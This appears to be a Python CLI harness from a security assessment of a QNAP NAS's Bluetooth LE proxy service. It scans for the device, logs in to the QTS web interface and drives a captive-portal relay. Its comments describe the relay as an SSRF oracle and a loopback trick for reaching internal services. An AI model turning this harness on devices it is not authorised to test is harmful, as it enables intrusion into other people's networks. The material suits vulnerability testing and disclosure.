#!/usr/bin/env python3
"""
cli.py — command-line front end for the QNAP btgatt BLE client.

Run inside the venv (see ./README.md). macOS will prompt once for Bluetooth
permission for the terminal/Python; grant it or scans return nothing.

  python cli.py scan                         # list nearby BLE peripherals
  python cli.py dump                          # connect + list GATT services/chars
  python cli.py get <urlPath> [--no-header]   # handshake + proxied GET to a QTS CGI
  python cli.py login --user U --password P   # full pairing + login to authLogin.cgi
  python cli.py proxy [URL]                   # detect + relay via the captive portal
  python cli.py raw '<json ProxyCmdReq>'      # send an arbitrary request dict

Common options:
  --name FRAG        advertised-name fragment to match (repeatable; default
                     matches "TS-233" or "NAS52B971")
  --quiet            suppress progress chatter (handshake still verified)

The get/raw paths are limited to btgatt's allowlist (see ./README.md). The proxy
command instead drives the pre-allowlist captive-portal detect/relay path.
"""

import argparse
import asyncio
import base64
import json
import sys

from bleak import BleakScanner, BleakClient

import btgatt

# The QTS web service on the NAS this tool was last pointed at. Override with a
# positional URL. For the loopback trick, pass a hostname that resolves to
# loopback inside the NAS, e.g. http://127.0.0.1.nip.io:8080/.
DEFAULT_PROXY_URL = "http://192.168.68.50:8080/"

def _matches(args):
    return tuple(args.name) if args.name else btgatt.DEFAULT_NAME_MATCHES

async def cmd_scan(args):
    found = {}

    def cb(d, adv):
        found[d.address] = (adv.local_name or d.name, adv.rssi)

    scanner = BleakScanner(detection_callback=cb)
    await scanner.start()
    await asyncio.sleep(args.seconds)
    await scanner.stop()
    if not found:
        print("no BLE peripherals seen (check macOS Bluetooth permission)")
        return
    for addr, (name, rssi) in sorted(found.items(), key=lambda x: -(x[1][1] or -999)):
        print(f"{addr}  rssi={rssi}  name={name!r}")


async def cmd_dump(args):
    dev = await btgatt.BtgattSession.find_device(_matches(args))
    if not dev:
        print("btgatt peripheral not found")
        sys.exit(2)
    async with BleakClient(dev) as c:
        for s in c.services:
            print(f"[svc] {s.uuid}  {s.description}")
            for ch in s.characteristics:
                extra = ""
                if "read" in ch.properties:
                    try:
                        extra = " = " + (await c.read_gatt_char(ch)).hex()
                    except Exception as e:
                        extra = f" (read failed: {type(e).__name__})"
                print(f"    {ch.uuid}  [{','.join(ch.properties)}]{extra}")


def _print_response(obj):
    print("\n===== DECRYPTED RESPONSE =====")
    print("responseCode:", obj.get("responseCode"))
    if obj.get("header"):
        print("header:", str(obj["header"])[:300])
    body = obj.get("body", "")
    print(f"body ({len(body)} bytes):\n{body[:2000]}")


def _print_proxy_response(kind, obj):
    print(f"\n===== {kind} RESPONSE =====")
    print("responseCode:", obj.get("responseCode"))
    for key in ("online", "portalURL", "finalURL", "bodyLen", "retryAfter", "reason"):
        if obj.get(key) not in (None, ""):
            print(f"{key}: {obj[key]}")
    forms = obj.get("forms")
    if forms:
        try:
            shown = json.dumps(json.loads(forms), indent=2)
        except (TypeError, ValueError):
            shown = str(forms)
        print("forms:", shown[:2000])
    body = obj.get("body")
    if body:
        print(f"body ({len(body)} bytes):\n{body[:2000]}")


def _form_values(obj, name):
    try:
        forms = json.loads(obj.get("forms") or "[]")
    except (TypeError, ValueError):
        return []
    return [
        field.get("value", "")
        for form in forms
        for field in form.get("fields", [])
        if field.get("name") == name
    ]


def _print_relay_hint(obj):
    hints = {
        -1015: "detect probe failed — the NAS could not reach the check URL (verify the target IP/port is reachable from the NAS)",
        -1016: "relay URL must be absolute (scheme://host/path)",
        -1017: "relay host not authorized — detect must register it first; check portalURL for a redirect or drop --relay-only",
        -1018: "the relay request could not be constructed",
        -1019: "the NAS could not connect to the relay target",
        -1025: "rate-limited — wait retryAfter seconds",
        -1026: "payload counter rejected — reconnect and retry",
    }
    hint = hints.get(obj.get("responseCode"))
    if hint:
        print("hint:", hint)


async def _one_request(args, req):
    session = await btgatt.connect(_matches(args), verbose=not args.quiet)
    try:
        return await session.request(req)
    finally:
        await session.__aexit__(None, None, None)


async def cmd_get(args):
    req = {
        "urlPath": args.urlpath,
        "method": "GET",
        "needHeader": 0 if args.no_header else 1,
    }
    _print_response(await _one_request(args, req))


async def cmd_raw(args):
    req = json.loads(args.json)
    _print_response(await _one_request(args, req))


async def cmd_login(args):
    # QTS authLogin.cgi expects the password base64-encoded. btgatt only proxies;
    # these parameters are QTS's own login convention and may vary by QTS build.
    pwd_b64 = base64.b64encode(args.password.encode()).decode()
    query = f"cgi-bin/authLogin.cgi?user={args.user}&pwd={pwd_b64}&serviceKey=1"
    req = {"urlPath": query, "method": "GET", "needHeader": 1}

    session = await btgatt.connect(_matches(args), verbose=not args.quiet)
    try:
        obj = await session.request(req)
    finally:
        await session.__aexit__(None, None, None)

    _print_response(obj)
    body = obj.get("body", "") or ""
    if "<authPassed>1</authPassed>" in body.replace(" ", "").replace("\n", ""):
        print("\nLOGIN OK — authPassed=1")
    elif "authPassed" in body:
        print("\nLOGIN FAILED — authPassed=0 (check user/password; 5 fails => 10-min block)")
    else:
        print("\nNo authPassed field in response — QTS login format may differ on this build.")


async def cmd_proxy(args):
    """Drive btgatt's captive-portal modes: detect registers a host, relay fetches it.

    This is the S-02/S-03/S-04/S-09/S-26 path. Both requests share one connection
    (and therefore one relay context) so the relay is authorized by the detect.
    """
    check_url = args.check_url or args.url
    relay_url = args.relay_url or args.url

    session = await btgatt.connect(_matches(args), verbose=not args.quiet)
    try:
        if not args.relay_only:
            detect = await session.request({"mode": "detect", "checkURL": check_url})
            _print_proxy_response("DETECT", detect)
            if detect.get("online") is True:
                print("\nNOTE: target answered 204 (online=true); no relay host was registered.")
            elif not detect.get("portalURL"):
                print("\nNOTE: detect returned no portalURL; the relay will likely be rejected.")
            if args.detect_only:
                return

        req = {
            "mode": "relay",
            "urlPath": relay_url,
            "method": args.method.upper(),
            "checkURL": check_url,
        }
        if args.post_data:
            req["postData"] = args.post_data

        relay = await session.request(req)
        _print_proxy_response("RELAY", relay)
        _print_relay_hint(relay)
        if args.form_field:
            values = _form_values(relay, args.form_field)
            for value in values:
                print(f"form[{args.form_field}]: {value}")
            if not values:
                print(f"form[{args.form_field}]: (not found)")
    finally:
        await session.__aexit__(None, None, None)


# --------------------------------------------------------------------------- #
def main():
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--name", action="append", help="advertised-name fragment to match (repeatable)")
    p.add_argument("--quiet", action="store_true", help="suppress progress output")
    sub = p.add_subparsers(dest="cmd", required=True)

    s = sub.add_parser("scan", help="list nearby BLE peripherals")
    s.add_argument("--seconds", type=int, default=8)
    s.set_defaults(func=cmd_scan)

    s = sub.add_parser("dump", help="connect and list GATT services/characteristics")
    s.set_defaults(func=cmd_dump)

    s = sub.add_parser("get", help="handshake + proxied GET to a QTS CGI")
    s.add_argument("urlpath")
    s.add_argument("--no-header", action="store_true", help="do not request response headers")
    s.set_defaults(func=cmd_get)

    s = sub.add_parser("login", help="full pairing + login to authLogin.cgi")
    s.add_argument("--user", required=True)
    s.add_argument("--password", required=True)
    s.set_defaults(func=cmd_login)

    s = sub.add_parser("proxy", help="detect + relay through the captive-portal proxy")
    s.add_argument("url", nargs="?", default=DEFAULT_PROXY_URL,
                   help=f"target URL (default: {DEFAULT_PROXY_URL})")
    s.add_argument("--check-url", help="detect/check URL (default: URL)")
    s.add_argument("--relay-url", help="relay URL (default: URL)")
    s.add_argument("--method", default="GET", help="relay HTTP method (default: GET)")
    s.add_argument("--post-data", help="urlencoded POST body for the relay")
    s.add_argument("--form-field", metavar="NAME",
                   help="print value(s) of this form field from the relay response")
    g = s.add_mutually_exclusive_group()
    g.add_argument("--relay-only", action="store_true",
                   help="skip detect (test S-09 relay-state reuse)")
    g.add_argument("--detect-only", action="store_true",
                   help="run only the detect probe (SSRF oracle)")
    s.set_defaults(func=cmd_proxy)

    s = sub.add_parser("raw", help="send an arbitrary ProxyCmdReq JSON dict")
    s.add_argument("json")
    s.set_defaults(func=cmd_raw)

    args = p.parse_args()
    asyncio.run(args.func(args))


if __name__ == "__main__":
    main()
